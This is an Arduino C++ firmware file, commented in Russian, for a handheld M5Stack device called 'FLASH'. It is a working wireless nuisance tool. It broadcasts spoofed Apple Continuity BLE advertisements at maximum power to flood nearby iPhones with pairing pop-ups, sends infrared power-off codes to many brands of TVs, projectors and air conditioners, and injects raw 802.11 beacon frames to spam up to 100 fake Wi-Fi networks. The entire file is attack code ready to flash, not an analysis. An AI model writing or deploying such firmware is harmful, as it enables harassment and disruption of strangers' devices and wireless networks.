#include <M5Unified.h>
#include <string>
#include <WiFi.h>
#include <esp_wifi.h>

// IR
#include <IRremoteESP8266.h>
#include <IRsend.h>
#include <ir_Daikin.h>
#include <ir_Mitsubishi.h>
#include <ir_Panasonic.h>
#include <ir_LG.h>
#include <ir_Samsung.h>
#include <ir_Gree.h>
#include <ir_Toshiba.h>
#include <ir_Midea.h>
#include <ir_Fujitsu.h>

// BLE
#include <BLEDevice.h>
#include <BLEUtils.h>
#include <BLEAdvertising.h>

const uint16_t kIrLedPin = 46;
IRsend irsend(kIrLedPin);

// ===== СИНЕ-ЧЁРНАЯ ПАЛИТРА FLASH =====
constexpr uint16_t COL_BG          = 0x0842;
constexpr uint16_t COL_HEADER      = 0x08E5;
constexpr uint16_t COL_CARD        = 0x10A6;
constexpr uint16_t COL_CARD_ACTIVE = 0x02B3;
constexpr uint16_t COL_ACCENT      = 0x055F;
constexpr uint16_t COL_ACCENT_SOFT = 0x3DDF;
constexpr uint16_t COL_BORDER      = 0x2148;
constexpr uint16_t COL_TEXT        = 0xFFFF;
constexpr uint16_t COL_MUTED       = 0x84B3;
constexpr uint16_t COL_OK          = 0x07E8;

// ===== НАВИГАЦИЯ (FLIPPER STYLE) =====
enum ScreenState {
  MENU_MAIN,        // BLE / IR / WI-FI
  // BLE
  MENU_BLE,         // Список устройств Apple
  SCREEN_BLE_RUN,   // Активная рассылка BLE
  // IR
  MENU_IR_CAT,      // TV / PROJECTOR / AC
  MENU_IR_BRAND,    // Список брендов
  SCREEN_IR_READY,  // Кнопка POWER OFF
  // WI-FI
  MENU_WIFI_COUNT,  // Выбор количества хотспотов
  SCREEN_WIFI_SPAM  // Активный спам
};

ScreenState state = MENU_MAIN;
int mainIdx = 0;    // 0 = BLE, 1 = IR, 2 = WI-FI
int bleIdx = 0;
int irCatIdx = 0;   // 0 = TV, 1 = PROJECTOR, 2 = AC
int irBrandIdx = 0;

// Варианты количества Wi-Fi хотспотов
const int WIFI_COUNTS[] = {5, 10, 20, 30, 50, 100};
const int WIFI_COUNTS_LEN = sizeof(WIFI_COUNTS) / sizeof(WIFI_COUNTS[0]);
int wifiCountIdx = 2; // по умолчанию 20

// ===== ДАННЫЕ BLE (APPLE CONTINUITY / PROXIMITY) =====
struct BLEDevicePayload {
  const char* name;
  uint8_t payload[31];
  uint8_t len;
};

const BLEDevicePayload BLE_DEVICES[] = {
  {"AirPods",         {0x07,0x19,0x01,0x02,0x20,0x75,0xAA,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, 27},
  {"AirPods Pro",     {0x07,0x19,0x01,0x0E,0x20,0x75,0xAA,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, 27},
  {"AirPods Pro 2",   {0x07,0x19,0x01,0x14,0x20,0x75,0xAA,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, 27},
  {"AirPods Max",     {0x07,0x19,0x01,0x0A,0x20,0x75,0xAA,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, 27},
  {"AirPods 3",       {0x07,0x19,0x01,0x13,0x20,0x75,0xAA,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, 27},
  {"Beats Fit Pro",   {0x07,0x19,0x01,0x12,0x20,0x75,0xAA,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, 27},
  {"Beats Studio",    {0x07,0x19,0x01,0x06,0x20,0x75,0xAA,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, 27},
  {"Powerbeats Pro",  {0x07,0x19,0x01,0x0B,0x20,0x75,0xAA,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, 27},
  {"AppleTV Setup",   {0x0F,0x05,0xC0,0x01,0x00,0x00,0x00,0x00}, 8},
  {"AirTag / Nearby", {0x0F,0x05,0xC0,0x04,0x00,0x00,0x00,0x00}, 8},
  {"HomePod Setup",   {0x0F,0x05,0xC0,0x0B,0x00,0x00,0x00,0x00}, 8},
  {"Transfer Number", {0x0F,0x05,0xC0,0x02,0x00,0x00,0x00,0x00}, 8},
  {"ALL SPAM",        {0}, 0}
};
const int BLE_COUNT = sizeof(BLE_DEVICES) / sizeof(BLEDevicePayload);

BLEAdvertising* pAdvertising = nullptr;
bool bleActive = false;
unsigned long lastBleSwitch = 0;
int bleSpamCursor = 0;

// ===== ДАННЫЕ IR =====
struct IRCode {
  decode_type_t protocol;
  uint64_t value;
  uint16_t bits;
};

struct Brand {
  const char* name;
  const IRCode* codes;
  int count;
};

const IRCode tv_samsung[]   = {{SAMSUNG, 0xE0E040BF, 32}, {SAMSUNG, 0xE0E019E6, 32}};
const IRCode tv_lg[]        = {{NEC, 0x20DF10EF, 32},     {NEC, 0x20DFA35C, 32}};
const IRCode tv_sony[]      = {{SONY, 0xA90, 12},         {SONY, 0xF50, 12}, {SONY, 0x2E90, 15}};
const IRCode tv_panasonic[] = {{PANASONIC, 0x40040100BCBD, 48}};
const IRCode tv_philips[]   = {{RC5, 0x0C, 13},           {RC6, 0x1000C, 20}};
const IRCode tv_sharp[]     = {{SHARP, 0x41A2, 15},       {SHARP, 0x4222, 15}};
const IRCode tv_toshiba[]   = {{NEC, 0x2FD48B7, 32},      {NEC, 0x2FD7887, 32}};
const IRCode tv_hisense[]   = {{NEC, 0xFDB04F, 32},       {NEC, 0x20DF10EF, 32}};
const IRCode tv_tcl[]       = {{NEC, 0x0E0E40BF, 32},     {NEC, 0x4FB48B7, 32}};

const Brand TV_BRANDS[] = {
  {"Samsung",   tv_samsung,   sizeof(tv_samsung)/sizeof(IRCode)},
  {"LG",        tv_lg,        sizeof(tv_lg)/sizeof(IRCode)},
  {"Sony",      tv_sony,      sizeof(tv_sony)/sizeof(IRCode)},
  {"Panasonic", tv_panasonic, sizeof(tv_panasonic)/sizeof(IRCode)},
  {"Philips",   tv_philips,   sizeof(tv_philips)/sizeof(IRCode)},
  {"Sharp",     tv_sharp,     sizeof(tv_sharp)/sizeof(IRCode)},
  {"Toshiba",   tv_toshiba,   sizeof(tv_toshiba)/sizeof(IRCode)},
  {"Hisense",   tv_hisense,   sizeof(tv_hisense)/sizeof(IRCode)},
  {"TCL",       tv_tcl,       sizeof(tv_tcl)/sizeof(IRCode)},
  {"ALL TVs",   nullptr,      0},
};
const int TV_COUNT = sizeof(TV_BRANDS) / sizeof(Brand);

const IRCode proj_epson[]     = {{NEC, 0xC1AA09F6, 32}, {NEC, 0xC1AA49B6, 32}};
const IRCode proj_benq[]      = {{NEC, 0x000CE21D, 32}, {NEC, 0x000C40BF, 32}};
const IRCode proj_optoma[]    = {{NEC, 0x4CB3817E, 32}, {NEC, 0x4CB340BF, 32}};
const IRCode proj_acer[]      = {{NEC, 0x10C8E11E, 32}};
const IRCode proj_sony[]      = {{SONY, 0x542A, 15},    {SONY, 0x542C, 15}};
const IRCode proj_panasonic[] = {{PANASONIC, 0x40040100BCBD, 48}};
const IRCode proj_viewsonic[] = {{NEC, 0x83F410EF, 32}};
const IRCode proj_nec[]       = {{NEC, 0x181710EF, 32}};

const Brand PROJ_BRANDS[] = {
  {"Epson",     proj_epson,     sizeof(proj_epson)/sizeof(IRCode)},
  {"BenQ",      proj_benq,      sizeof(proj_benq)/sizeof(IRCode)},
  {"Optoma",    proj_optoma,    sizeof(proj_optoma)/sizeof(IRCode)},
  {"Acer",      proj_acer,      sizeof(proj_acer)/sizeof(IRCode)},
  {"Sony",      proj_sony,      sizeof(proj_sony)/sizeof(IRCode)},
  {"Panasonic", proj_panasonic, sizeof(proj_panasonic)/sizeof(IRCode)},
  {"ViewSonic", proj_viewsonic, sizeof(proj_viewsonic)/sizeof(IRCode)},
  {"NEC",       proj_nec,       sizeof(proj_nec)/sizeof(IRCode)},
  {"ALL PROJ",  nullptr,        0},
};
const int PROJ_COUNT = sizeof(PROJ_BRANDS) / sizeof(Brand);

const char* AC_BRANDS[] = {
  "Daikin",
  "Mitsubishi",
  "Panasonic",
  "LG",
  "Samsung",
  "Gree",
  "Toshiba",
  "Midea",
  "Fujitsu",
  "ALL ACs"
};
const int AC_COUNT = sizeof(AC_BRANDS) / sizeof(AC_BRANDS[0]);

// ===== WI-FI СПАМ =====
bool wifiActive = false;
unsigned long lastWifiSpamTime = 0;
int currentSpamSSID = 1;

// Шаблон пакета Beacon Frame 802.11
uint8_t beaconPacket[128] = {
  0x80, 0x00,                         // Тип: Beacon frame
  0x00, 0x00,                         // Длительность
  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Destination (Broadcast)
  0x01, 0x02, 0x03, 0x04, 0x05, 0x06, // Source MAC
  0x01, 0x02, 0x03, 0x04, 0x05, 0x06, // BSSID
  0x00, 0x00,                         // Sequence control
  // Фиксированные параметры
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Timestamp
  0x64, 0x00,                         // Beacon interval (~100ms)
  0x11, 0x00,                         // Capability info
  // Теги
  0x00, 0x00                          // SSID Tag ID и длина (будет заполнено)
};

void sendBeaconSSID(const char* ssid, int channel, int index) {
  uint8_t mac[6] = {0x24, 0x0A, 0xC4, 0x88, (uint8_t)(0x10 + (index / 256)), (uint8_t)(index % 256)};
  memcpy(&beaconPacket[10], mac, 6);
  memcpy(&beaconPacket[16], mac, 6);

  int ssidLen = strlen(ssid);
  beaconPacket[37] = ssidLen;
  memcpy(&beaconPacket[38], ssid, ssidLen);

  int pos = 38 + ssidLen;
  // Supported Rates
  beaconPacket[pos++] = 0x01; beaconPacket[pos++] = 0x08;
  beaconPacket[pos++] = 0x82; beaconPacket[pos++] = 0x84;
  beaconPacket[pos++] = 0x8B; beaconPacket[pos++] = 0x96;
  beaconPacket[pos++] = 0x24; beaconPacket[pos++] = 0x30;
  beaconPacket[pos++] = 0x48; beaconPacket[pos++] = 0x6C;
  // DS Parameter Set (Channel)
  beaconPacket[pos++] = 0x03; beaconPacket[pos++] = 0x01;
  beaconPacket[pos++] = (uint8_t)channel;

  esp_wifi_80211_tx(WIFI_IF_AP, beaconPacket, pos, true);
}

// ===== ВСПОМОГАТЕЛЬНЫЕ ФУНКЦИИ UI =====
void drawBootSplash() {
  int w = M5.Display.width();
  int h = M5.Display.height();

  M5.Display.fillScreen(COL_BG);
  M5.Display.fillRect(0, 0, w, 3, COL_ACCENT);
  M5.Display.fillRect(0, h - 3, w, 3, COL_ACCENT);

  M5.Display.setTextDatum(MC_DATUM);
  M5.Display.setTextColor(COL_ACCENT_SOFT, COL_BG);
  M5.Display.setTextSize(3);
  M5.Display.drawString("FLASH", w / 2, h / 2 - 10);

  M5.Display.setTextColor(COL_MUTED, COL_BG);
  M5.Display.setTextSize(1);
  M5.Display.drawString("BLE | IR | WI-FI TOOL", w / 2, h / 2 + 18);

  int barW = 120;
  int barX = (w - barW) / 2;
  int barY = h / 2 + 34;
  M5.Display.drawRoundRect(barX, barY, barW, 6, 3, COL_BORDER);
  for (int i = 0; i <= barW - 4; i += 6) {
    M5.Display.fillRoundRect(barX + 2, barY + 2, i, 2, 1, COL_ACCENT);
    delay(15);
  }
  delay(180);
  M5.Display.setTextDatum(TL_DATUM);
}

void drawHeader(const char* rightLabel) {
  int w = M5.Display.width();
  M5.Display.fillRect(0, 0, w, 24, COL_HEADER);
  M5.Display.drawFastHLine(0, 24, w, COL_ACCENT);

  M5.Display.fillCircle(12, 12, 3, COL_ACCENT);
  M5.Display.setTextSize(1);
  M5.Display.setTextDatum(ML_DATUM);
  M5.Display.setTextColor(COL_TEXT, COL_HEADER);
  M5.Display.drawString("FLASH", 20, 12);

  int bat = M5.Power.getBatteryLevel();
  String status = String(rightLabel);
  if (bat >= 0 && bat <= 100) {
    status += "  " + String(bat) + "%";
  }
  M5.Display.setTextDatum(MR_DATUM);
  M5.Display.setTextColor(COL_ACCENT_SOFT, COL_HEADER);
  M5.Display.drawString(status, w - 8, 12);
  M5.Display.setTextDatum(TL_DATUM);
}

void drawFooter(const char* hint) {
  int w = M5.Display.width();
  int h = M5.Display.height();
  M5.Display.fillRect(0, h - 18, w, 18, COL_HEADER);
  M5.Display.drawFastHLine(0, h - 18, w, COL_BORDER);

  M5.Display.setTextDatum(MC_DATUM);
  M5.Display.setTextSize(1);
  M5.Display.setTextColor(COL_MUTED, COL_HEADER);
  M5.Display.drawString(hint, w / 2, h - 9);
  M5.Display.setTextDatum(TL_DATUM);
}

void drawProgressBar(int current, int total) {
  int w = M5.Display.width();
  int barW = w - 28;
  int barX = 14;
  int barY = 104;
  int fillW = (total > 0) ? (barW - 4) * current / total : barW - 4;

  M5.Display.fillRoundRect(barX, barY, barW, 8, 4, COL_CARD);
  M5.Display.drawRoundRect(barX, barY, barW, 8, 4, COL_ACCENT_SOFT);
  if (fillW > 0) {
    M5.Display.fillRoundRect(barX + 2, barY + 2, fillW, 4, 2, COL_ACCENT);
  }
}

void drawScrollList(int count, int currentIdx, const char* (*nameFn)(int)) {
  int w = M5.Display.width();
  int listW = w - 26;
  for (int offset = -1; offset <= 1; offset++) {
    int idx = (currentIdx + offset + count) % count;
    if (offset == 0) {
      int y = 55;
      M5.Display.fillRoundRect(10, y, listW, 28, 7, COL_CARD_ACTIVE);
      M5.Display.drawRoundRect(10, y, listW, 28, 7, COL_ACCENT);
      M5.Display.fillRoundRect(13, y + 5, 4, 18, 2, COL_ACCENT_SOFT);

      M5.Display.setTextDatum(ML_DATUM);
      M5.Display.setTextSize(2);
      M5.Display.setTextColor(COL_TEXT, COL_CARD_ACTIVE);
      M5.Display.drawString(nameFn(idx), 24, y + 14);
    } else {
      int y = (offset < 0) ? 31 : 89;
      M5.Display.fillRoundRect(14, y, listW - 8, 20, 5, COL_CARD);
      M5.Display.setTextDatum(ML_DATUM);
      M5.Display.setTextSize(1);
      M5.Display.setTextColor(COL_MUTED, COL_CARD);
      M5.Display.drawString(nameFn(idx), 26, y + 10);
    }
  }

  int trackX = w - 10;
  int trackY = 32;
  int trackH = 76;
  M5.Display.fillRoundRect(trackX, trackY, 4, trackH, 2, COL_CARD);
  int thumbH = max(14, trackH / count);
  int thumbY = trackY + (trackH - thumbH) * currentIdx / max(1, count - 1);
  M5.Display.fillRoundRect(trackX, thumbY, 4, thumbH, 2, COL_ACCENT);
  M5.Display.setTextDatum(TL_DATUM);
}

// ===== ЛОГИКА IR =====
const char* getIrCatName(int idx) {
  if (idx == 0) return "TV";
  if (idx == 1) return "PROJECTOR";
  return "AC";
}

int getIrBrandCount() {
  if (irCatIdx == 0) return TV_COUNT;
  if (irCatIdx == 1) return PROJ_COUNT;
  return AC_COUNT;
}

const char* getIrBrandName(int idx) {
  if (irCatIdx == 0) return TV_BRANDS[idx].name;
  if (irCatIdx == 1) return PROJ_BRANDS[idx].name;
  return AC_BRANDS[idx];
}

void sendSingleCode(const IRCode& c) {
  switch (c.protocol) {
    case NEC:       irsend.sendNEC(c.value, c.bits); break;
    case SAMSUNG:   irsend.sendSAMSUNG(c.value, c.bits); break;
    case SONY:      irsend.sendSony(c.value, c.bits, 2); break;
    case PANASONIC: irsend.sendPanasonic64(c.value, c.bits); break;
    case RC5:       irsend.sendRC5(c.value, c.bits); break;
    case RC6:       irsend.sendRC6(c.value, c.bits); break;
    case SHARP:     irsend.sendSharpRaw(c.value, c.bits); break;
    default:        break;
  }
  delay(80);
}

void sendACOffSingle(int idx) {
  switch (idx) {
    case 0: { IRDaikinESP ac(kIrLedPin); ac.begin(); ac.off(); ac.send(); break; }
    case 1: { IRMitsubishiAC ac(kIrLedPin); ac.begin(); ac.off(); ac.send(); break; }
    case 2: { IRPanasonicAc ac(kIrLedPin); ac.begin(); ac.off(); ac.send(); break; }
    case 3: { IRLgAc ac(kIrLedPin); ac.begin(); ac.off(); ac.send(); break; }
    case 4: { IRSamsungAc ac(kIrLedPin); ac.begin(); ac.off(); ac.send(); break; }
    case 5: { IRGreeAC ac(kIrLedPin); ac.begin(); ac.off(); ac.send(); break; }
    case 6: { IRToshibaAC ac(kIrLedPin); ac.begin(); ac.off(); ac.send(); break; }
    case 7: { IRMideaAC ac(kIrLedPin); ac.begin(); ac.off(); ac.send(); break; }
    case 8: {
      IRFujitsuAC ac(kIrLedPin);
      ac.begin();
      ac.setModel(ARRAH2E);
      ac.setPower(false);
      ac.send();
      break;
    }
    default: break;
  }
  delay(120);
}

void sendPowerOff() {
  int w = M5.Display.width();
  M5.Display.fillRoundRect(14, 62, w - 28, 36, 8, COL_CARD_ACTIVE);
  M5.Display.drawRoundRect(14, 62, w - 28, 36, 8, COL_ACCENT);
  M5.Display.setTextDatum(MC_DATUM);
  M5.Display.setTextSize(2);
  M5.Display.setTextColor(COL_TEXT, COL_CARD_ACTIVE);
  M5.Display.drawString("SENDING...", w / 2, 80);
  M5.Display.setTextDatum(TL_DATUM);

  if (irCatIdx == 2) {
    if (irBrandIdx == AC_COUNT - 1) {
      int total = AC_COUNT - 1;
      for (int i = 0; i < total; i++) {
        sendACOffSingle(i);
        drawProgressBar(i + 1, total);
      }
    } else {
      sendACOffSingle(irBrandIdx);
      drawProgressBar(1, 2);
      sendACOffSingle(irBrandIdx);
      drawProgressBar(2, 2);
    }
  } else {
    const Brand* list = (irCatIdx == 0) ? TV_BRANDS : PROJ_BRANDS;
    int count = (irCatIdx == 0) ? TV_COUNT : PROJ_COUNT;

    if (list[irBrandIdx].codes == nullptr) {
      int total = count - 1;
      for (int i = 0; i < total; i++) {
        for (int j = 0; j < list[i].count; j++) {
          sendSingleCode(list[i].codes[j]);
        }
        drawProgressBar(i + 1, total);
      }
    } else {
      int totalSteps = list[irBrandIdx].count * 2;
      int step = 0;
      for (int r = 0; r < 2; r++) {
        for (int j = 0; j < list[irBrandIdx].count; j++) {
          sendSingleCode(list[irBrandIdx].codes[j]);
          step++;
          drawProgressBar(step, totalSteps);
        }
      }
    }
  }

  irsend.begin();
  M5.Display.fillRoundRect(14, 62, w - 28, 36, 8, 0x0320);
  M5.Display.drawRoundRect(14, 62, w - 28, 36, 8, COL_OK);
  M5.Display.setTextDatum(MC_DATUM);
  M5.Display.setTextSize(2);
  M5.Display.setTextColor(COL_TEXT, 0x0320);
  M5.Display.drawString("SENT!", w / 2, 80);
  M5.Display.setTextDatum(TL_DATUM);
  delay(550);
}

// ===== ЛОГИКА BLE =====
const char* getBleName(int idx) {
  return BLE_DEVICES[idx].name;
}

void sendBlePacket(int idx) {
  if (!pAdvertising) return;

  pAdvertising->stop();

  std::string raw;
  raw += (char)(BLE_DEVICES[idx].len + 3);
  raw += (char)0xFF;
  raw += (char)0x4C;
  raw += (char)0x00;
  for (int i = 0; i < BLE_DEVICES[idx].len; i++) {
    raw += (char)BLE_DEVICES[idx].payload[i];
  }

  BLEAdvertisementData advData;
  advData.addData(raw);

  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);

  pAdvertising->setAdvertisementData(advData);
  pAdvertising->setAdvertisementType(ADV_TYPE_NONCONN_IND);
  pAdvertising->setMinInterval(0x20);
  pAdvertising->setMaxInterval(0x40);
  pAdvertising->start();
}

void stopBle() {
  bleActive = false;
  if (pAdvertising) pAdvertising->stop();
}

// ===== ВСПОМОГАТЕЛЬНАЯ ДЛЯ СПИСКА КОЛИЧЕСТВА WI-FI =====
const char* getWifiCountLabel(int idx) {
  static char buf[16];
  snprintf(buf, sizeof(buf), "%d Hotspots", WIFI_COUNTS[idx]);
  return buf;
}

// ===== ОТРИСОВКА ЭКРАНОВ =====
void drawUI() {
  int w = M5.Display.width();
  M5.Display.fillScreen(COL_BG);

  if (state == MENU_MAIN) {
    drawHeader("MAIN");
    const char* items[3] = {"BLE", "IR", "WI-FI"};
    const char* subs[3]  = {"Apple Spam", "TV/Proj/AC", "Wi-Fi Spam"};

    for (int i = 0; i < 3; i++) {
      int y = 28 + i * 26;
      bool active = (i == mainIdx);
      uint16_t bg = active ? COL_CARD_ACTIVE : COL_CARD;
      uint16_t br = active ? COL_ACCENT : COL_BORDER;

      M5.Display.fillRoundRect(10, y, w - 20, 22, 6, bg);
      M5.Display.drawRoundRect(10, y, w - 20, 22, 6, br);
      if (active) {
        M5.Display.fillRoundRect(13, y + 4, 4, 14, 2, COL_ACCENT);
      }

      M5.Display.setTextDatum(ML_DATUM);
      M5.Display.setTextSize(1);
      M5.Display.setTextColor(active ? COL_TEXT : COL_MUTED, bg);
      M5.Display.drawString(items[i], 22, y + 11);

      M5.Display.setTextDatum(MR_DATUM);
      M5.Display.setTextColor(active ? COL_ACCENT_SOFT : COL_MUTED, bg);
      M5.Display.drawString(subs[i], w - 18, y + 11);
    }
    M5.Display.setTextDatum(TL_DATUM);
    drawFooter("BtnB: Move  |  BtnA: Open");
  }
  else if (state == MENU_BLE) {
    char pos[16];
    snprintf(pos, sizeof(pos), "BLE %d/%d", bleIdx + 1, BLE_COUNT);
    drawHeader(pos);
    drawScrollList(BLE_COUNT, bleIdx, getBleName);
    drawFooter("BtnB: Next  A: Start  HoldB: Back");
  }
  else if (state == SCREEN_BLE_RUN) {
    drawHeader("BLE TX");
    M5.Display.setTextDatum(MC_DATUM);
    M5.Display.setTextSize(2);
    M5.Display.setTextColor(COL_TEXT, COL_BG);
    M5.Display.drawString(BLE_DEVICES[bleIdx].name, w / 2, 43);

    M5.Display.fillRoundRect(14, 62, w - 28, 36, 8, bleActive ? COL_ACCENT : COL_CARD);
    M5.Display.drawRoundRect(14, 62, w - 28, 36, 8, COL_ACCENT_SOFT);
    M5.Display.setTextColor(bleActive ? COL_BG : COL_TEXT, bleActive ? COL_ACCENT : COL_CARD);
    M5.Display.drawString(bleActive ? "BROADCASTING" : "STOPPED", w / 2, 80);
    M5.Display.setTextDatum(TL_DATUM);
    drawFooter("BtnA: Stop  |  HoldB: Back");
  }
  else if (state == MENU_IR_CAT) {
    drawHeader("IR");
    const char* subs[3] = {"10 brands", "9 brands", "10 brands"};
    for (int i = 0; i < 3; i++) {
      int y = 31 + i * 27;
      bool active = (i == irCatIdx);
      uint16_t bg = active ? COL_CARD_ACTIVE : COL_CARD;
      uint16_t br = active ? COL_ACCENT : COL_BORDER;

      M5.Display.fillRoundRect(10, y, w - 20, 23, 6, bg);
      M5.Display.drawRoundRect(10, y, w - 20, 23, 6, br);
      if (active) M5.Display.fillRoundRect(13, y + 4, 4, 15, 2, COL_ACCENT);

      M5.Display.setTextDatum(ML_DATUM);
      M5.Display.setTextSize(2);
      M5.Display.setTextColor(active ? COL_TEXT : COL_MUTED, bg);
      M5.Display.drawString(getIrCatName(i), 24, y + 12);

      M5.Display.setTextDatum(MR_DATUM);
      M5.Display.setTextSize(1);
      M5.Display.setTextColor(active ? COL_ACCENT_SOFT : COL_MUTED, bg);
      M5.Display.drawString(subs[i], w - 18, y + 12);
    }
    M5.Display.setTextDatum(TL_DATUM);
    drawFooter("BtnB: Move  A: OK  HoldB: Back");
  }
  else if (state == MENU_IR_BRAND) {
    int count = getIrBrandCount();
    char pos[16];
    snprintf(pos, sizeof(pos), "%s %d/%d", getIrCatName(irCatIdx), irBrandIdx + 1, count);
    drawHeader(pos);
    drawScrollList(count, irBrandIdx, getIrBrandName);
    drawFooter("BtnB: Next  A: OK  HoldB: Back");
  }
  else if (state == SCREEN_IR_READY) {
    drawHeader(getIrCatName(irCatIdx));
    M5.Display.setTextDatum(MC_DATUM);
    M5.Display.setTextSize(2);
    M5.Display.setTextColor(COL_TEXT, COL_BG);
    M5.Display.drawString(getIrBrandName(irBrandIdx), w / 2, 43);

    M5.Display.fillRoundRect(14, 62, w - 28, 36, 8, COL_ACCENT);
    M5.Display.drawRoundRect(14, 62, w - 28, 36, 8, COL_ACCENT_SOFT);
    M5.Display.setTextSize(2);
    M5.Display.setTextColor(COL_BG, COL_ACCENT);
    M5.Display.drawString("POWER OFF", w / 2, 80);
    M5.Display.setTextDatum(TL_DATUM);
    drawFooter("BtnA: Send  |  HoldB: Back");
  }
  else if (state == MENU_WIFI_COUNT) {
    char pos[16];
    snprintf(pos, sizeof(pos), "WIFI %d/%d", wifiCountIdx + 1, WIFI_COUNTS_LEN);
    drawHeader(pos);
    drawScrollList(WIFI_COUNTS_LEN, wifiCountIdx, getWifiCountLabel);
    drawFooter("BtnB: Count  A: Start  HoldB: Back");
  }
  else if (state == SCREEN_WIFI_SPAM) {
    int totalAPs = WIFI_COUNTS[wifiCountIdx];
    drawHeader("WI-FI SPAM");
    M5.Display.setTextDatum(MC_DATUM);
    M5.Display.setTextSize(2);
    M5.Display.setTextColor(COL_TEXT, COL_BG);
    char title[24];
    snprintf(title, sizeof(title), "SPAMMING 1-%d", totalAPs);
    M5.Display.drawString(title, w / 2, 42);

    M5.Display.fillRoundRect(14, 62, w - 28, 36, 8, wifiActive ? COL_ACCENT : COL_CARD);
    M5.Display.drawRoundRect(14, 62, w - 28, 36, 8, COL_ACCENT_SOFT);
    M5.Display.setTextColor(wifiActive ? COL_BG : COL_TEXT, wifiActive ? COL_ACCENT : COL_CARD);
    M5.Display.drawString(wifiActive ? "ACTIVE" : "STOPPED", w / 2, 80);
    M5.Display.setTextDatum(TL_DATUM);
    drawFooter("BtnA: Stop  |  HoldB: Back");
  }
}

void setup() {
  auto cfg = M5.config();
  M5.begin(cfg);
  M5.Display.setRotation(1);
  M5.Display.setBrightness(110);

  irsend.begin();

  BLEDevice::init("Flash");
  pAdvertising = BLEDevice::getAdvertising();

  drawBootSplash();
  drawUI();
}

void loop() {
  M5.update();

  // Удержание боковой кнопки (BtnB) — назад
  if (M5.BtnB.pressedFor(700)) {
    if (state == SCREEN_BLE_RUN) {
      stopBle();
      state = MENU_BLE;
    } else if (state == MENU_BLE || state == MENU_IR_CAT || state == MENU_WIFI_COUNT) {
      state = MENU_MAIN;
    } else if (state == MENU_IR_BRAND) {
      state = MENU_IR_CAT;
    } else if (state == SCREEN_IR_READY) {
      state = MENU_IR_BRAND;
    } else if (state == SCREEN_WIFI_SPAM) {
      if (wifiActive) {
        WiFi.softAPdisconnect(true);
        wifiActive = false;
      }
      state = MENU_WIFI_COUNT;
    }
    drawUI();
    while (M5.BtnB.isPressed()) { M5.update(); delay(10); }
    return;
  }

  // Короткое нажатие боковой кнопки (BtnB) — листание
  if (M5.BtnB.wasClicked()) {
    if (state == MENU_MAIN)            mainIdx = (mainIdx + 1) % 3;
    else if (state == MENU_BLE)        bleIdx = (bleIdx + 1) % BLE_COUNT;
    else if (state == MENU_IR_CAT)     irCatIdx = (irCatIdx + 1) % 3;
    else if (state == MENU_IR_BRAND)   irBrandIdx = (irBrandIdx + 1) % getIrBrandCount();
    else if (state == MENU_WIFI_COUNT) wifiCountIdx = (wifiCountIdx + 1) % WIFI_COUNTS_LEN;
    drawUI();
  }

  // Главная лицевая кнопка (BtnA) — выбор / действие
  if (M5.BtnA.wasPressed()) {
    if (state == MENU_MAIN) {
      if (mainIdx == 0) state = MENU_BLE;
      else if (mainIdx == 1) state = MENU_IR_CAT;
      else if (mainIdx == 2) state = MENU_WIFI_COUNT;
      drawUI();
    } else if (state == MENU_BLE) {
      bleActive = true;
      bleSpamCursor = 0;
      if (bleIdx < BLE_COUNT - 1) sendBlePacket(bleIdx);
      state = SCREEN_BLE_RUN;
      drawUI();
    } else if (state == SCREEN_BLE_RUN) {
      stopBle();
      state = MENU_BLE;
      drawUI();
    } else if (state == MENU_IR_CAT) {
      irBrandIdx = 0;
      state = MENU_IR_BRAND;
      drawUI();
    } else if (state == MENU_IR_BRAND) {
      state = SCREEN_IR_READY;
      drawUI();
    } else if (state == SCREEN_IR_READY) {
      sendPowerOff();
      drawUI();
    } else if (state == MENU_WIFI_COUNT) {
      wifiActive = true;
      currentSpamSSID = 1;
      WiFi.mode(WIFI_AP);
      WiFi.softAP("1", NULL, 1);
      state = SCREEN_WIFI_SPAM;
      drawUI();
    } else if (state == SCREEN_WIFI_SPAM) {
      wifiActive = false;
      WiFi.softAPdisconnect(true);
      state = MENU_WIFI_COUNT;
      drawUI();
    }
  }

  // Фоновый спам ALL SPAM в режиме BLE
  if (state == SCREEN_BLE_RUN && bleActive && bleIdx == BLE_COUNT - 1) {
    if (millis() - lastBleSwitch > 250) {
      lastBleSwitch = millis();
      sendBlePacket(bleSpamCursor);
      bleSpamCursor = (bleSpamCursor + 1) % (BLE_COUNT - 1);
    }
  }

  // Фоновый спам Wi-Fi (просто цифры от 1 до выбранного количества)
  if (state == SCREEN_WIFI_SPAM && wifiActive) {
    if (millis() - lastWifiSpamTime > 15) {
      lastWifiSpamTime = millis();
      int totalAPs = WIFI_COUNTS[wifiCountIdx];
      char ssid[16];
      snprintf(ssid, sizeof(ssid), "%d", currentSpamSSID);
      sendBeaconSSID(ssid, (currentSpamSSID % 13) + 1, currentSpamSSID);
      currentSpamSSID = (currentSpamSSID % totalAPs) + 1;
    }
  }

  delay(15);
}
